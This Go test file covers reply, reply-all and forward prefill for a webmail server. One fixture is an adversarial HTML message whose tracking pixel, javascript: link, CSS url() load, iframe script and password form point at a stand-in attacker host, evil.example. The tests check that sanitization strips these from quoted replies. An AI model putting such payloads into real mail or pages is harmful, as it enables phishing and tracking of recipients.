package server

import (
	"bytes"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"git.assilvestrar.club/lourenco/squaresphere"
	"git.assilvestrar.club/lourenco/squaresphere/internal/mailparse"
	"git.assilvestrar.club/lourenco/squaresphere/internal/web"
	"github.com/emersion/go-message"
)

// replyTestServer builds the real templates over the draft seam and a message
// source, so a reply prefill can be driven end to end.
func replyTestServer(t *testing.T, saver DraftStore, src MessageSource) *Server {
	t.Helper()
	ren, err := web.New(squaresphere.Templates())
	if err != nil {
		t.Fatalf("web.New: %v", err)
	}
	return New(slog.New(slog.NewTextHandler(io.Discard, nil)), ren, nil,
		WithDraftStore(saver), WithComposeLimits(1<<20, 2), WithMessageSource(src))
}

// replyOriginal is the opened message every reply test builds from. The account
// is alice@example.org, so its To carries the account itself (dropped from a
// reply-all Cc).
func replyOriginal() *OpenedMessage {
	return &OpenedMessage{UID: 42, Message: &mailparse.Message{
		Header: mailparse.Header{
			Subject:   "Original subject",
			From:      []mailparse.Address{{Name: "Bob", Mailbox: "bob", Host: "example.test"}},
			To:        []mailparse.Address{{Mailbox: "alice", Host: "example.org"}},
			Cc:        []mailparse.Address{{Name: "Carol", Mailbox: "carol", Host: "example.test"}},
			Date:      time.Date(2026, time.March, 4, 10, 30, 0, 0, time.UTC),
			MessageID: "orig-1@example.test",
		},
		Plain: "line one\nline two",
	}}
}

// quotedPayloadHTML is the adversarial HTML part the quote tests attack with:
// a tracking pixel, a javascript: link, a CSS url() load, an iframe srcdoc and
// a credential form — the primitives sanitization review P1-1 found riding out
// in a quoted reply under the user's own identity.
const quotedPayloadHTML = `<p>Account notice</p>` +
	`<img src="https://evil.example/pixel.png" width="1" height="1">` +
	`<a href="javascript:alert(1)">verify</a>` +
	`<div style="background-image: url(https://evil.example/bg.png)">panel</div>` +
	`<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>` +
	`<form action="https://evil.example/steal"><input name="password"></form>`

// quotedPayloadOriginal is the opened message whose HTML part carries the
// laundering payload; its plain part stays the benign fixture body.
func quotedPayloadOriginal() *OpenedMessage {
	orig := replyOriginal()
	orig.Message.HTML = quotedPayloadHTML
	return orig
}

// assertNoQuotedPayload fails when body still carries any laundering primitive
// from quotedPayloadHTML: an image (a remote pixel or an unattached cid:
// reference), a script URL, a CSS load, an iframe, a form or an input.
func assertNoQuotedPayload(t *testing.T, body string) {
	t.Helper()
	for _, banned := range []string{
		"pixel.png", "<img", "javascript:", "url(", "<iframe", "srcdoc", "<form", "<input",
	} {
		if strings.Contains(body, banned) {
			t.Errorf("quoted body kept %q:\n%s", banned, body)
		}
	}
}

// TestComposePrefillSanitizesQuotedHTML proves the prefill path: the body the
// compose form is opened with has the original's laundering primitives already
// stripped, while the attribution and the blockquote still frame the quote.
func TestComposePrefillSanitizesQuotedHTML(t *testing.T) {
	actions := map[string]composeAction{"reply": composeReply, "forward": composeForward}
	for name, action := range actions {
		t.Run(name, func(t *testing.T) {
			var page composePage
			applyComposePrefill(&page, "alice@example.org", quotedPayloadOriginal().Message, action)

			if !page.HTML {
				t.Fatalf("prefill did not select the HTML body: %q", page.Body)
			}
			assertNoQuotedPayload(t, page.Body)
			for _, want := range []string{"<blockquote>", "</blockquote>", "<p>Account notice</p>", "<div>panel</div>"} {
				if !strings.Contains(page.Body, want) {
					t.Errorf("prefilled quote lost %q:\n%s", want, page.Body)
				}
			}
		})
	}
}

// TestComposeReplyPrefillsAndThreads drives GET /compose/reply and then the
// draft save: the form is prefilled with the reply recipients, subject and
// quoted body, and the saved message carries the In-Reply-To and References
// headers that thread it to the original.
func TestComposeReplyPrefillsAndThreads(t *testing.T) {
	saver := &fakeDraftSaver{}
	s := replyTestServer(t, saver, &fakeMessageSource{opened: replyOriginal()})

	rec := httptest.NewRecorder()
	s.handleComposeReply(rec, composeRequest(http.MethodGet, "/compose/reply?folder=INBOX&uid=42", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("handleComposeReply status = %d, want 200", rec.Code)
	}
	form := rec.Body.String()
	for _, want := range []string{
		`name="to" type="text" autocomplete="off" value="&#34;Bob&#34; &lt;bob@example.test&gt;"`,
		`name="subject" type="text" value="Re: Original subject"`,
		`name="in_reply_to" value="&lt;orig-1@example.test&gt;"`,
		`name="references" value="&lt;orig-1@example.test&gt;"`,
		"&gt; line one",
		"&gt; line two",
	} {
		if !strings.Contains(form, want) {
			t.Errorf("reply form missing %q:\n%s", want, form)
		}
	}

	body, contentType := composeMultipart(t, map[string]string{
		"csrf_token":  "csrf-1",
		"to":          `"Bob" <bob@example.test>`,
		"subject":     "Re: Original subject",
		"body":        "> line one\n> line two",
		"body_format": "text",
		"in_reply_to": "<orig-1@example.test>",
		"references":  "<orig-1@example.test>",
	}, nil)
	req := composeRequest(http.MethodPost, "/compose/draft", body)
	req.Header.Set("Content-Type", contentType)
	req.Header.Set("HX-Request", "true")

	rec = httptest.NewRecorder()
	s.handleComposeDraft(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("handleComposeDraft status = %d, want 200 (body %q)", rec.Code, rec.Body.String())
	}
	if saver.calls != 1 {
		t.Fatalf("SaveDraft calls = %d, want 1", saver.calls)
	}

	e, err := message.Read(bytes.NewReader(saver.raw))
	if err != nil {
		t.Fatalf("message.Read saved reply: %v", err)
	}
	if got := e.Header.Get("In-Reply-To"); got != "<orig-1@example.test>" {
		t.Errorf("saved In-Reply-To = %q, want <orig-1@example.test>", got)
	}
	if got := e.Header.Get("References"); got != "<orig-1@example.test>" {
		t.Errorf("saved References = %q, want <orig-1@example.test>", got)
	}
	if got, _ := e.Header.Text("Subject"); got != "Re: Original subject" {
		t.Errorf("saved Subject = %q, want Re: Original subject", got)
	}
	if got := e.Header.Get("To"); !strings.Contains(got, "bob@example.test") {
		t.Errorf("saved To = %q, want bob@example.test", got)
	}
}

// TestComposeReplyUsesReplyToAndReferences proves the prefill honours the
// decoded Reply-To (reply recipient) and the full References chain (threading),
// not the From address and the original Message-ID alone.
func TestComposeReplyUsesReplyToAndReferences(t *testing.T) {
	orig := replyOriginal()
	orig.Message.Header.ReplyTo = []mailparse.Address{{Name: "Support", Mailbox: "support", Host: "example.test"}}
	orig.Message.Header.References = []string{"root@example.test", "mid@example.test"}
	s := replyTestServer(t, &fakeDraftSaver{}, &fakeMessageSource{opened: orig})

	rec := httptest.NewRecorder()
	s.handleComposeReply(rec, composeRequest(http.MethodGet, "/compose/reply?folder=INBOX&uid=42", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("handleComposeReply status = %d, want 200", rec.Code)
	}
	form := rec.Body.String()
	for _, want := range []string{
		`name="to" type="text" autocomplete="off" value="&#34;Support&#34; &lt;support@example.test&gt;"`,
		`name="in_reply_to" value="&lt;orig-1@example.test&gt;"`,
		`name="references" value="&lt;root@example.test&gt; &lt;mid@example.test&gt; &lt;orig-1@example.test&gt;"`,
	} {
		if !strings.Contains(form, want) {
			t.Errorf("reply form missing %q:\n%s", want, form)
		}
	}
	if strings.Contains(form, `autocomplete="off" value="&#34;Bob&#34;`) {
		t.Errorf("reply To kept the From address instead of the Reply-To:\n%s", form)
	}
}

// TestComposeReplyAllCopiesCcMinusSelf pins the reply-all prefill: the original
// Cc is copied, the original To (the account itself) is not.
func TestComposeReplyAllCopiesCcMinusSelf(t *testing.T) {
	s := replyTestServer(t, &fakeDraftSaver{}, &fakeMessageSource{opened: replyOriginal()})

	rec := httptest.NewRecorder()
	s.handleComposeReplyAll(rec, composeRequest(http.MethodGet, "/compose/reply-all?folder=INBOX&uid=42", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("handleComposeReplyAll status = %d, want 200", rec.Code)
	}
	form := rec.Body.String()
	if !strings.Contains(form, `id="compose-cc"`) || !strings.Contains(form, "carol@example.test") {
		t.Errorf("reply-all form is missing the original Cc:\n%s", form)
	}
	// The Cc field itself, not the page around it: the mailbox chrome the form is
	// drawn in names the signed-in account, which is not the reply's recipient
	// list (v2.0 ticket 07).
	cc := form[strings.Index(form, `id="compose-cc"`):]
	cc, _, _ = strings.Cut(cc, ">")
	if strings.Contains(cc, "alice@example.org") || strings.Contains(cc, "&#34;Alice&#34;") {
		t.Errorf("reply-all form kept the account itself on Cc: %s", cc)
	}
}

// TestComposeForwardPrefillsHeaderBlock pins the forward prefill: no recipients
// and a body carrying the original header block.
func TestComposeForwardPrefillsHeaderBlock(t *testing.T) {
	s := replyTestServer(t, &fakeDraftSaver{}, &fakeMessageSource{opened: replyOriginal()})

	rec := httptest.NewRecorder()
	s.handleComposeForward(rec, composeRequest(http.MethodGet, "/compose/forward?folder=INBOX&uid=42", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("handleComposeForward status = %d, want 200", rec.Code)
	}
	form := rec.Body.String()
	for _, want := range []string{
		`name="subject" type="text" value="Fwd: Original subject"`,
		"Forwarded message",
		"Subject: Original subject",
	} {
		if !strings.Contains(form, want) {
			t.Errorf("forward form missing %q:\n%s", want, form)
		}
	}
	if strings.Contains(form, `name="to" type="text" autocomplete="off" value="`+"&#34;Bob") {
		t.Errorf("forward prefilled a recipient:\n%s", form)
	}
	if strings.Contains(form, "in_reply_to") {
		t.Errorf("forward carried a threading header:\n%s", form)
	}
}

// TestComposePrefillWithoutSourceRendersError keeps a reply with no opener from
// rendering a blank prefilled form.
func TestComposePrefillWithoutSourceRendersError(t *testing.T) {
	tests := []struct {
		name string
		src  MessageSource
		uid  string
	}{
		{"no source", nil, "42"},
		{"no uid", &fakeMessageSource{opened: replyOriginal()}, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := replyTestServer(t, &fakeDraftSaver{}, tt.src)
			rec := httptest.NewRecorder()
			s.handleComposeReply(rec, composeRequest(http.MethodGet, "/compose/reply?folder=INBOX&uid="+tt.uid, nil))
			if rec.Code != http.StatusOK {
				t.Fatalf("status = %d, want 200", rec.Code)
			}
			if !strings.Contains(rec.Body.String(), "could not be opened") {
				t.Errorf("form missing the open error:\n%s", rec.Body.String())
			}
		})
	}
}
